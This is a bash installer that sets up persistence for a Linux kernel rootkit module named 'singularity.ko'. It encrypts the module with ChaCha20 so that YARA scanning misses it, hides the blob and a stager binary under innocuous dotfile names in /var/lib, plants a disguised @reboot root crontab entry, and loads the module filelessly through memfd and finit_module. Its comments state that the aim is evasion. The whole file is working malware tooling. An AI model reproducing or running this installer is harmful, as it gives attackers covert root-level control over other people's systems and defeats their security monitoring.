#!/bin/bash
# persist/stager is a checked-in fallback binary; `make release-artifacts`
# rebuilds the canonical dist/stager. Keep the two in sync when stager.c
# changes (cp dist/stager persist/stager).
# Persistence v3 installer — encrypted blob + stager + cron trigger
#
# Disk artifacts (all innocuous names, no rootkit strings):
#   /var/lib/.cache_sysdata    ← chacha20-encrypted .ko (YARA-proof)
#   /var/lib/.cache_helper        ← generic stager binary (~14KB, stripped)
#   root crontab: 1 line @reboot trigger (no "singularity" in the line)
#
# After module arms: the .ko and conf are NOT on disk in plaintext.
# The stager + blob remain but contain no identifiable strings.
#
# Uninstall: persist/uninstall_persist_v3.sh
#
# Usage: install_persist_v3.sh <path/to/singularity.ko>

set -e
KO_SRC="${1:?usage: $0 <path/to/singularity.ko>}"
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

BLOB_PATH="/var/lib/.cache_sysdata"
STAGER_PATH="/var/lib/.cache_helper"
CRON_TAG="# SYS_CACHE_INIT"

echo "[*] persistence v3 install"

# ---- 1. use pre-built stager (requires make release to have run) ----
STAGER_BIN="$SCRIPT_DIR/../dist/stager"
if [ ! -x "$STAGER_BIN" ]; then
    STAGER_BIN="$SCRIPT_DIR/stager"
fi
if [ ! -x "$STAGER_BIN" ]; then
    echo "[-] stager not found — run 'make release' first" >&2
    exit 1
fi
echo "[+] stager: $(stat -c %s "$STAGER_BIN") bytes"

# ---- 2. encrypt .ko into blob ----
CHACHA_TOOL="$SCRIPT_DIR/../dist/chacha_tool"
BLOB_KEY_FILE="$SCRIPT_DIR/../.blob_key"
[ -f "$BLOB_KEY_FILE" ] || BLOB_KEY_FILE="$SCRIPT_DIR/../dist/.blob_key"
if [ ! -x "$CHACHA_TOOL" ] || [ ! -f "$BLOB_KEY_FILE" ]; then
    echo "[-] dist/chacha_tool or dist/.blob_key not found — run 'make release' first" >&2
    exit 1
fi
BLOB_KEY_HEX=$(cat "$BLOB_KEY_FILE")
"$CHACHA_TOOL" enc "$BLOB_KEY_HEX" < "$KO_SRC" > /tmp/.cache_blob
BLOB_SIZE=$(stat -c %s /tmp/.cache_blob)
echo "[+] blob: $BLOB_SIZE bytes (chacha20 encrypted, key-separated)"

# ---- 3. deploy stager + blob ----
sudo -n cp "$STAGER_BIN" "$STAGER_PATH"
sudo -n chmod 755 "$STAGER_PATH"
sudo -n mv /tmp/.cache_blob "$BLOB_PATH"
sudo -n chmod 600 "$BLOB_PATH"
echo "[+] deployed: $STAGER_PATH + $BLOB_PATH"

# ---- 4. cron trigger (1 line, innocuous) ----
CRON_LINE="@reboot $STAGER_PATH $BLOB_PATH $CRON_TAG"
EXISTING=$(sudo -n crontab -l 2>/dev/null || true)
if echo "$EXISTING" | grep -q "$CRON_TAG"; then
    echo "[*] cron already installed"
else
    echo "$EXISTING"$'\n'"$CRON_LINE" | sudo -n crontab -
    echo "[+] cron trigger installed"
fi

# ---- 5. load now (without reboot) ----
sudo -n "$STAGER_PATH" "$BLOB_PATH" 2>/dev/null && echo "[+] module loaded now" || echo "[*] module load deferred to next boot"

echo ""
echo "[+] DONE. boot→armed: cron fires → stager → decrypt → memfd → finit_module"
echo "[i] uninstall: sudo bash $SCRIPT_DIR/uninstall_persist_v3.sh"
